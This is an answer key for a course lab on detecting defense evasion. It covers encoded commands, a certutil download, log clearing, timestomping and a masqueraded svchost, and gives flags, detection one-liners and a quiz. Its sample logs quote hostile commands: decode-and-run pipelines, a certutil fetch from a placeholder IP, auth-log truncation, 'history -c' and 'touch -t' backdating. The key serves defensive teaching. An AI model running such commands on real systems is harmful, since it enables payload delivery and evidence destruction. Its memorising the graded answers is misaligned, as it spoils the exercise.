# Answers: Defense Evasion (detection)

Course: SEC-100 (Cybersecurity Essentials) · Module 21 · Level 100

Worked solutions for every lab exercise, with the reasoning and the dead ends worth knowing. All output
below was produced against the samples in `lab/telemetry/`. The recovered markers / answers are:

- **Encoded-command marker (Linux):** `SEC100{b64-payload-decoded}`
- **Encoded-command marker (PowerShell `-enc`):** `SEC100{ps-enc-decoded}`
- **LOLBin abused to download:** `certutil` (`certutil.exe`)
- **Log-clear Windows Event ID:** `1102`
- **Timestomped file:** `/usr/share/.cache/update.sh`
- **Masquerading process image:** `C:\Users\Public\svchost.exe`

Set up first (either option from `lab/README.md`), then create your findings file:

```bash
cd ../lab
python3 -I check.py --template      # blank findings.json
# ...solve, filling in findings.json...
python3 -I check.py                 # expect Score: 6/6
```

A completed `findings.json` looks like:

```json
{
  "decoded_marker":     "SEC100{b64-payload-decoded}",
  "ps_enc_marker":      "SEC100{ps-enc-decoded}",
  "lolbin":             "certutil.exe",
  "logclear_event_id":  "1102",
  "timestomped_file":   "/usr/share/.cache/update.sh",
  "masquerade_image":   "C:\\Users\\Public\\svchost.exe"
}
```

---

## Exercise 1 — Decode the obfuscated command

Find the Base64 blob, then decode it:

```console
$ grep base64 telemetry/process_exec.log
2026-11-03T09:02:12Z | 2301 | 2201 | 1001 | mwong | /home/mwong | echo IyEvYmluL3NoC...<blob>... | base64 -d | sh

$ grep base64 telemetry/process_exec.log | grep -oE '[A-Za-z0-9+/=]{40,}' | base64 -d
#!/bin/sh
# Simulated second-stage command -- BENIGN, lab marker only.
# A real loader would fetch and run code here; this just prints a marker.
echo "SEC100{b64-payload-decoded}"
```

The marker is **`SEC100{b64-payload-decoded}`** — what the decoded command would print.

**Bonus — the PowerShell `-enc` blob** in `sysmon.jsonl` is Base64 of **UTF-16LE** text (that is what
PowerShell's `-EncodedCommand` expects), so a plain `base64 -d` gives you text with null bytes between the
characters. Decode it as UTF-16LE:

```console
$ python3 -c "import base64;print(base64.b64decode('VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAiAFMARQBDADEAMAAwAHsAcABzAC0AZQBuAGMALQBkAGUAYwBvAGQAZQBkAH0AIgA=').decode('utf-16-le'))"
Write-Output "SEC100{ps-enc-decoded}"
```

Marker: **`SEC100{ps-enc-decoded}`**.

**Reasoning:** Base64 is **encoding, not encryption** — no key, trivially reversible. Its only purpose
here is to dodge a naive string match and a human skim; decoding it is one command. In production, the
cleaner catch is **PowerShell Script-Block Logging (Event ID 4104)**, which records the *decoded* script
block exactly as PowerShell ran it, so the analyst never even has to decode by hand.

**Dead end worth knowing:** piping the Windows `-enc` blob straight to `base64 -d | strings` works but is
clumsy; knowing it is UTF-16LE is the clean path, and it is a very common real-world gotcha.

## Exercise 2 — Flag the living-off-the-land download

List the command lines and look for a trusted binary doing something it shouldn't:

```console
$ jq -r 'select(.EventID==1).CommandLine' telemetry/sysmon.jsonl
C:\Windows\explorer.exe
"WINWORD.EXE" /n "C:\Users\jsmith\Downloads\invoice_q4.docm"
cmd.exe /c powershell -nop -w hidden -enc VwBy...
powershell -nop -w hidden -enc VwBy...
certutil.exe -urlcache -split -f http://192.0.2.10/u.txt C:\Users\jsmith\AppData\Local\Temp\payload.bin
"C:\Users\Public\svchost.exe" -k netsvcs
C:\Windows\System32\svchost.exe -k netsvcs -p
"chrome.exe"
\??\C:\Windows\system32\conhost.exe 0xffffffff
```

The offender is **`certutil.exe`** used with `-urlcache -split -f` against an `http://` URL. `certutil`
is a legitimate, Microsoft-signed certificate utility — but here it is being used purely to **download a
file** (ATT&CK T1218 / T1105). That is a documented LOLBAS abuse.

Answer: `lolbin` = **`certutil.exe`** (the checker accepts `certutil` with or without the `.exe` or a
path).

**Reasoning and the common mistake:** do **not** key your detection on the binary *name* — `certutil.exe`
is everywhere and almost always benign, so a name-only rule is all false positives. The signal is **binary
+ arguments + context**: `certutil` + download flags + an external HTTP URL, *and* its parent is
`powershell.exe` whose parent is `WINWORD.EXE` (a Word document spawning a download chain — textbook
malicious ancestry). This is exactly why command-line and parent-process logging are non-negotiable.

## Exercise 3 — Spot the log-clearing event

```console
$ grep -i cleared telemetry/security_events.jsonl
{"UtcTime":"2026-11-03 09:09:58","EventID":1102,"Channel":"Security","Message":"The audit log was cleared","SubjectUserName":"jsmith",...}

$ jq 'select(.Message|test("cleared"))' telemetry/security_events.jsonl
{
  "UtcTime": "2026-11-03 09:09:58",
  "EventID": 1102,
  "Channel": "Security",
  "Message": "The audit log was cleared",
  "SubjectUserName": "jsmith",
  ...
}
```

Answer: `logclear_event_id` = **`1102`**.

**Reasoning:** clearing the Windows Security log (ATT&CK T1070.001) writes **Event ID 1102 — "The audit
log was cleared"** into the log, recording *who* did it (`jsmith`) and *when*. The attempt to destroy
evidence creates evidence. A 1102 outside a known maintenance window is one of the highest-fidelity alerts
in security monitoring and should page a human.

**Linux parallels (note them, not graded):** `shell_history` and `process_exec.log` show
`sudo bash -c ': > /var/log/auth.log'` (truncating the auth log) and `history -c` (wiping shell history).
The process-execution/auditd record still captured the commands, which is the point — **kernel-level
auditing shipped off-host survives a later `history -c`.**

## Exercise 4 — Identify the timestomped file

Compare `mtime` against `ctime` in the filesystem snapshot:

```console
$ python3 -I -c "import csv;
[print(r['path'], r['mtime'], r['ctime']) for r in csv.DictReader(open('telemetry/filesystem.csv'))
 if r['mtime'][:4] < r['ctime'][:4]]"
/usr/share/.cache/update.sh 2020-01-01T00:00:00Z 2026-11-03T09:05:18Z
```

Answer: `timestomped_file` = **`/usr/share/.cache/update.sh`**.

**Reasoning:** `touch -t` (seen in the logs: `touch -t 202001010000.00 /usr/share/.cache/update.sh`) can
move a file's **mtime** backwards, but it **cannot** set the Linux **ctime** (inode change time) — the
kernel updates `ctime` whenever the inode's metadata changes, and there is no user-space way to backdate
it. So a file whose **mtime (2020) is years older than its ctime (2026)** has been timestomped
(ATT&CK T1070.006). Corroborating details: the file is a 5.9 MB copy of `/usr/bin/python3` hidden in a
dot-directory (`sudo cp /usr/bin/python3 /usr/share/.cache/update.sh`), masquerading as an old cached
update.

**Dead ends worth knowing:** sorting the directory by mtime alone would bury this file among 2020 files —
exactly the triage trick timestomping defeats. `/tmp/.x` is *recent* in every column (freshly dropped, not
stomped), and `/var/log/auth.log` is a 0-byte file (the truncated log from Ex. 3) — suspicious for other
reasons, but its timestamps are self-consistent, so it is not the timestomp answer.

## Exercise 5 — Catch the masquerading process

Compare every `svchost` entry's image path and parent:

```console
$ jq -r 'select(.Image|test("svchost";"i")) | [.Image,.ParentImage]|@tsv' telemetry/sysmon.jsonl
C:\Users\Public\svchost.exe      C:\Windows\explorer.exe
C:\Windows\System32\svchost.exe  C:\Windows\System32\services.exe
```

The second line is the **real** `svchost`: in `System32`, started by `services.exe`. The first is the
impostor — same *name*, but running from `C:\Users\Public\` and parented by `explorer.exe`.

Answer: `masquerade_image` = **`C:\Users\Public\svchost.exe`**.

**Reasoning:** `svchost.exe` is a core Windows service host that legitimately exists only in
`C:\Windows\System32\` and is always launched by `services.exe`. Copying the trusted *name* to a user
directory (ATT&CK T1036.005, Masquerading) lets malware blend into a process list full of legitimate
`svchost` instances. The defence is a **known-good baseline of path + parent (+ signature)** for sensitive
process names; anything off-baseline is caught at the door. Its `Hashes` field (`BADC0DE...FAKESVC`) also
won't match the Microsoft-signed binary — a second tell.

## Exercise 6 — Write your detections and pass the full check

A set of from-scratch detection one-liners (host or container):

```bash
# 1. Encoded command (Linux): any base64 decode pipeline
grep -nE 'base64 -d|base64 --decode' telemetry/process_exec.log telemetry/shell_history
# 1b. Encoded command (Windows -enc)
grep -oE '\-enc [A-Za-z0-9+/=]+' telemetry/sysmon.jsonl

# 2. LOLBin download: trusted binary + download args + URL
jq -r 'select(.EventID==1 and (.CommandLine|test("certutil|bitsadmin|mshta|regsvr32")) and (.CommandLine|test("http")))
       | .CommandLine' telemetry/sysmon.jsonl

# 3. Log clear
jq 'select(.EventID==1102 or (.Message|test("cleared";"i")))' telemetry/security_events.jsonl

# 4. Timestomp: mtime year older than ctime year
python3 -I -c "import csv;[print(r['path']) for r in csv.DictReader(open('telemetry/filesystem.csv')) if r['mtime'][:4]<r['ctime'][:4]]"

# 5. Masquerade: protected name off its known-good path/parent
jq -r 'select(.Image|test("svchost";"i")) | select((.Image|test("System32";"i")|not) or (.ParentImage|test("services.exe";"i")|not)) | .Image' telemetry/sysmon.jsonl
```

Fill in `findings.json` (see the completed example at the top) and run:

```console
$ python3 -I check.py
============================================================
SEC-100 M21 Defense Evasion - detection check
============================================================
[ OK ] decoded_marker
[ OK ] ps_enc_marker
[ OK ] lolbin
[ OK ] logclear_event_id
[ OK ] timestomped_file
[ OK ] masquerade_image
------------------------------------------------------------
Score: 6/6
============================================================
```

**Reasoning:** notice how each rule keys on a different *shape* of evidence — a **pattern** (Base64 /
`-enc`), a **binary+args+context** combo (LOLBin), a **specific Event ID** (1102), a **metadata
inconsistency** (mtime≪ctime), and a **path/parent baseline** (svchost). Those are precisely the rule
archetypes a real SIEM/EDR uses, and most map directly to published **Sigma** rules.

## Exercise 7 — Capstone: detection + mitigation write-up

A model report:

> **1. Obfuscated/encoded command — T1027 / T1140.**
> *Detection:* command-line logging (Sysmon EID 1 / Windows 4688) flagging long Base64 tokens and the
> `-enc`/`-w hidden`/`IEX`/`FromBase64String` strings; **PowerShell Script-Block Logging (EID 4104)**
> records the decoded block directly. On Linux, `auditd` execve records show the `base64 -d | sh`
> pipeline. *Mitigation:* enable script-block/transcription logging and constrained language mode;
> enable and ship `auditd`; EDR behavioural detection of decode-then-execute.
>
> **2. LOLBin download (certutil) — T1218 / T1105.**
> *Detection:* rule on **binary + argument + context** — `certutil` (or `bitsadmin`/`mshta`/`regsvr32`)
> with download flags and an external URL, especially with an anomalous parent chain
> (WINWORD → powershell → certutil). Sysmon EID 1 (command line + ParentImage) and EID 3 (network).
> *Mitigation:* application control with LOLBin-aware rules; block macros from the internet; egress
> filtering so arbitrary HTTP download destinations are unreachable.
>
> **3. Clear Windows event log — T1070.001.**
> *Detection:* **alert on Event ID 1102** (and 104) as high-severity; alert when a log source goes quiet.
> *Mitigation:* ship logs in real time to a **tamper-resistant central SIEM** the user can't reach, so the
> local clear destroys nothing; restrict who can clear logs; EDR tamper protection.
>
> **4. Timestomp — T1070.006.**
> *Detection:* compare **mtime vs ctime** (Linux) and **`$STANDARD_INFORMATION` vs `$FILE_NAME`** (NTFS);
> **File-Integrity Monitoring** alerts on any change regardless of the reported time. *Mitigation:* FIM
> (AIDE/Tripwire/Wazuh) over system directories; don't triage by mtime alone.
>
> **5. Masquerading svchost — T1036.005.**
> *Detection:* baseline of known-good **path + parent + signature** for protected process names; alert on
> `svchost`/`lsass`/`services` off-baseline (wrong directory, wrong parent, unsigned, misspelled).
> *Mitigation:* application control restricting where executables may run; protected-process baselines in
> EDR/Sysmon.
>
> **6. (Concept) encrypted / fronted C2 — T1573 / T1090.**
> *Detection:* metadata hunting — beacon periodicity, rare destinations, data-volume spikes, TLS/JA3 and
> SNI-vs-IP mismatches, long/high-entropy DNS. *Mitigation:* egress filtering, TLS inspection at the proxy
> where lawful, DNS monitoring.
>
> **Fix first: tamper-resistant centralised logging + an alert on Event ID 1102.** It is cheap, it is the
> foundation every other detection relies on (a rule is worthless if its log can be wiped), and the
> log-clear alert is among the highest-fidelity signals available. Everything else — script-block
> logging, Sysmon baselines, FIM — builds on having trustworthy, off-host logs.

**Reasoning:** the capstone forces the attacker→defender pivot `content.md` stresses: every artifact you
recovered maps to a concrete data source, a detection rule, and a mitigation, and the common thread is
**defence in depth** — no single sensor is trusted, and the *attempt to evade* is itself the alert.

---

## Self-check quiz

1. What does the Defense Evasion tactic (MITRE ATT&CK TA0005) cover, and what are its three broad
   ambitions?
2. Why is Base64 **encoding** not a real obstacle to an analyst, and what is the difference between
   encoding and encryption?
3. What is a **LOLBin / LOLBAS** binary, and why must a detection rule key on *arguments and parent*
   rather than the binary's name?
4. Clearing the Windows Security log is meant to destroy evidence. What single event does it create, and
   why is that event so valuable to a defender?
5. On Linux, which timestamp can `touch` **not** backdate, and how does that fact reveal a timestomped
   file?
6. The real `svchost.exe` lives where, and is started by which parent process? Name two tells that a
   `svchost.exe` is masquerading.
7. Name the two PowerShell/Windows logging features that make obfuscated and LOLBin activity visible, and
   say what each records.
8. Why does shipping logs to a central SIEM in real time defeat log-clearing on the host?
9. You cannot read encrypted C2 traffic. Name three pieces of **metadata** you can still hunt on to detect
   it.
10. Give one detection **and** one mitigation for each of: an encoded command, a certutil download, and a
    timestomped file.

### Answers

1. **Defense Evasion** is everything attackers do to **avoid, blind, or tamper with** security controls
   and the evidence they produce. Three ambitions: **don't be recognised** (obfuscation/encoding), **don't
   look malicious** (LOLBins, masquerading, injection), and **don't leave evidence / blind the sensor**
   (clear logs, timestomp, disable the agent) — plus hiding C2 traffic.
2. Base64 has **no key** and is trivially reversible (`base64 -d`), so it only *delays* a human or dodges a
   naive string match; it does not protect the content. **Encryption** uses a key and is not reversible
   without it. Encoding changes *form*, encryption protects *confidentiality*.
3. A **LOLBin** (LOLBAS on Windows, GTFOBins on Linux) is a **trusted, already-installed, signed** binary
   abused to do malicious work (e.g. `certutil` downloading a file). Because the binary is legitimate and
   ubiquitous, a name-only rule is all false positives; the malicious signal is the **argument +
   context/parent** combination.
4. It writes **Event ID 1102 — "The audit log was cleared"** — into the log, recording who cleared it and
   when. It is valuable because the attempt to destroy evidence *creates* high-fidelity evidence; a 1102
   outside maintenance is an incident.
5. `touch` cannot backdate the **ctime** (inode change time) — the kernel sets it on any metadata change.
   So a file whose **mtime is far older than its ctime** has had its mtime forged: a timestomp tell.
6. The real `svchost.exe` lives in **`C:\Windows\System32\`** and is started by **`services.exe`**. Tells
   of masquerading: wrong directory (e.g. `C:\Users\Public\`), wrong parent (e.g. `explorer.exe`), an
   unsigned / hash-mismatched binary, or a misspelled name (`scvhost.exe`). (Any two.)
7. **PowerShell Script-Block Logging (Event ID 4104)** — records the script block *as executed, decoded*,
   defeating obfuscation; and **Process Command-Line auditing (Windows Event ID 4688 with command line, or
   Sysmon Event ID 1)** — records the full command line and parent process, exposing LOLBin
   arguments/ancestry.
8. Because the **authoritative copy already lives off-host** on a system the endpoint user can't reach;
   clearing the *local* log destroys nothing, the clear event itself is captured centrally, and the sudden
   silence from the host is its own alert.
9. Any three: **beacon periodicity/timing**, **destination rarity** (a host no one else talks to), **data
   volume/upload spikes**, **TLS/JA3 fingerprints and certificate anomalies**, **SNI-vs-IP mismatch**
   (fronting), **long/high-entropy DNS subdomains** (tunnelling).
10. Examples — **encoded command:** detect with script-block logging (4104) / long-Base64 command-line
    rule; mitigate by enabling script-block logging and constrained language mode. **certutil download:**
    detect with a binary+args+parent rule (certutil + download flags + URL); mitigate with application
    control and egress filtering. **timestomped file:** detect with mtime-vs-ctime comparison / FIM;
    mitigate with File-Integrity Monitoring and not triaging by mtime alone. (Any valid pairing.)
